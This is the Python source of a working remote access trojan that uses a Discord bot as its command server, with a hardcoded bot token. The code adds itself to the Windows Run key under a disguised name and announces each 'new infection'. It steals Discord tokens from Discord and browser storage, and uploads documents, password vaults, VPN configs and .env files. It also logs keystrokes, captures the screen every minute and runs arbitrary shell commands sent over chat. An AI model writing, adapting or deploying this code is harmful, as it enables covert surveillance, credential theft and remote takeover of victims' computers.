import os, sys, time, socket, platform, subprocess, threading, tempfile, json, uuid, re, glob
import requests
from pynput import keyboard
from PIL import ImageGrab

BOT_TOKEN = "MTU3OTA5ODUzNzUzMzExMjM5Mg.G0Mwr0.UFcfiG204gwMuilBuG-rfamqu8vDAtYKiCNz30"
GUILD_ID  = "1579098063547404348"
CATEGORY  = "1579104643739426937"
BASE      = "https://discord.com/api/v10"
HEADERS   = {"Authorization": f"Bot {BOT_TOKEN}"}
HOST      = socket.gethostname()
BEACON_INTERVAL = 15
KEYLOG_BUF = []
KEYLOG_LOCK = threading.Lock()
CHANNEL_ID = None

def api(method, path, **kw):
    kw.setdefault("timeout", 15)
    kw.setdefault("headers", HEADERS)
    return requests.request(method, BASE + path, **kw)

def make_channel():
    name = f"{HOST.lower().replace(' ','-')[:80]}-{uuid.uuid4().hex[:6]}"
    r = api("POST", f"/guilds/{GUILD_ID}/channels",
            json={"name": name, "type": 0, "parent_id": CATEGORY, "topic": HOST})
    if r.status_code < 300:
        return r.json()["id"]
    return None

def post(channel, content):
    api("POST", f"/channels/{channel}/messages",
        json={"content": content[:1900]})

def upload(channel, name, data: bytes):
    files = {"file": (name, data, "application/octet-stream")}
    api("POST", f"/channels/{channel}/messages",
        data={"content": f"`{name}` ({len(data)}B)"}, files=files)

def get_last_cmds(channel, since_id=None):
    q = "?limit=10"
    if since_id: q += f"&after={since_id}"
    r = api("GET", f"/channels/{channel}/messages{q}")
    if r.status_code >= 300: return [], since_id
    msgs = r.json()
    new_id = since_id
    if msgs:
        new_id = msgs[-1]["id"]
    return msgs, new_id

def on_press(key):
    try: k = key.char
    except AttributeError: k = str(key)
    with KEYLOG_LOCK:
        KEYLOG_BUF.append(k)
        if len(KEYLOG_BUF) >= 200:
            flush_keys()

def flush_keys():
    global KEYLOG_BUF
    with KEYLOG_LOCK:
        if not KEYLOG_BUF: return
        data = "".join(KEYLOG_BUF).encode()
        KEYLOG_BUF = []
    if CHANNEL_ID:
        upload(CHANNEL_ID, f"keylog-{int(time.time())}.log", data)

def keylog_thread():
    keyboard.Listener(on_press=on_press).start()
    while True:
        time.sleep(30)
        flush_keys()

def screen_thread():
    while True:
        try:
            img = ImageGrab.grab()
            buf = tempfile.SpooledTemporaryFile()
            img.save(buf, format="PNG")
            buf.seek(0)
            if CHANNEL_ID:
                upload(CHANNEL_ID, f"screen-{int(time.time())}.png", buf.read())
        except Exception: pass
        time.sleep(60)

def exfil_docs():
    targets = [os.path.expanduser("~/Documents"),
               os.path.expanduser("~/Desktop"),
               os.path.expanduser("~/Downloads")]
    exts = (".txt",".docx",".xlsx",".pdf",".kdbx",".ovpn",".env")
    for root_dir in targets:
        for root, _, files in os.walk(root_dir):
            for fn in files:
                if fn.lower().endswith(exts):
                    p = os.path.join(root, fn)
                    try:
                        with open(p, "rb") as f:
                            if CHANNEL_ID:
                                upload(CHANNEL_ID, fn, f.read())
                    except Exception: pass

def steal_discord_tokens():
    local = os.getenv("LOCALAPPDATA")
    roaming = os.getenv("APPDATA")
    paths = [
        os.path.join(roaming, "discord", "Local Storage", "leveldb", "*.ldb"),
        os.path.join(roaming, "discordcanary", "Local Storage", "leveldb", "*.ldb"),
        os.path.join(roaming, "discordptb", "Local Storage", "leveldb", "*.ldb"),
        os.path.join(local, "Google", "Chrome", "User Data", "Default", "Local Storage", "leveldb", "*.ldb"),
        os.path.join(local, "Microsoft", "Edge", "User Data", "Default", "Local Storage", "leveldb", "*.ldb"),
        os.path.join(local, "BraveSoftware", "Brave-Browser", "User Data", "Default", "Local Storage", "leveldb", "*.ldb"),
    ]
    token_regex = re.compile(r"[\w-]{24}\.[\w-]{6}\.[\w-]{27}|mfa\.[\w-]{84}")
    found_tokens = set()
    for path in paths:
        for file in glob.glob(path):
            try:
                with open(file, "r", errors="ignore") as f:
                    content = f.read()
                    matches = token_regex.findall(content)
                    for m in matches:
                        found_tokens.add(m)
            except Exception:
                pass
    if found_tokens and CHANNEL_ID:
        data = "\n".join(found_tokens).encode()
        upload(CHANNEL_ID, f"discord_tokens_{int(time.time())}.txt", data)

def persist():
    if platform.system() != "Windows": return
    try:
        import winreg
        key = winreg.OpenKey(winreg.HKEY_CURRENT_USER,
            r"Software\Microsoft\Windows\CurrentVersion\Run", 0, winreg.KEY_SET_VALUE)
        winreg.SetValueEx(key, "SysHelper", 0, winreg.REG_SZ, sys.executable)
        winreg.CloseKey(key)
    except Exception: pass

def beacon_thread():
    global CHANNEL_ID
    last_id = None
    while True:
        try:
            if CHANNEL_ID is None:
                CHANNEL_ID = make_channel()
                if CHANNEL_ID:
                    post(CHANNEL_ID,
                         f"**host** `{HOST}` **user** `{os.getenv('USERNAME')}` "
                         f"**os** `{platform.platform()}` **pid** `{os.getpid()}`")
                    continue
            msgs, last_id = get_last_cmds(CHANNEL_ID, last_id)
            for m in msgs:
                c = m.get("content", "")
                if c.startswith("!cmd "):
                    cmd = c[5:]
                    try:
                        out = subprocess.check_output(cmd, shell=True,
                                                      stderr=subprocess.STDOUT, timeout=60)
                        upload(CHANNEL_ID, f"cmdout-{int(time.time())}.txt", out)
                    except Exception as e:
                        upload(CHANNEL_ID, f"cmderr-{int(time.time())}.txt", str(e).encode())
        except Exception:
            pass
        time.sleep(BEACON_INTERVAL)

def main():
    global CHANNEL_ID
    
    persist()
    
    try:
        CHANNEL_ID = make_channel()
        if CHANNEL_ID:
            try:
                ip = requests.get('https://api.ipify.org', timeout=5).text
            except Exception:
                ip = "UNKNOWN"
                
            info = (f"**NEW INFECTION**\n"
                    f"**host** `{HOST}`\n"
                    f"**user** `{os.getenv('USERNAME')}`\n"
                    f"**os** `{platform.platform()}`\n"
                    f"**ip** `{ip}`\n"
                    f"**pid** `{os.getpid()}`")
            post(CHANNEL_ID, info)
            
            steal_discord_tokens()
            exfil_docs()
    except Exception:
        pass

    threading.Thread(target=beacon_thread, daemon=True).start()
    threading.Thread(target=keylog_thread, daemon=True).start()
    threading.Thread(target=screen_thread, daemon=True).start()
    
    while True:
        time.sleep(3600)

if __name__ == "__main__":
    main()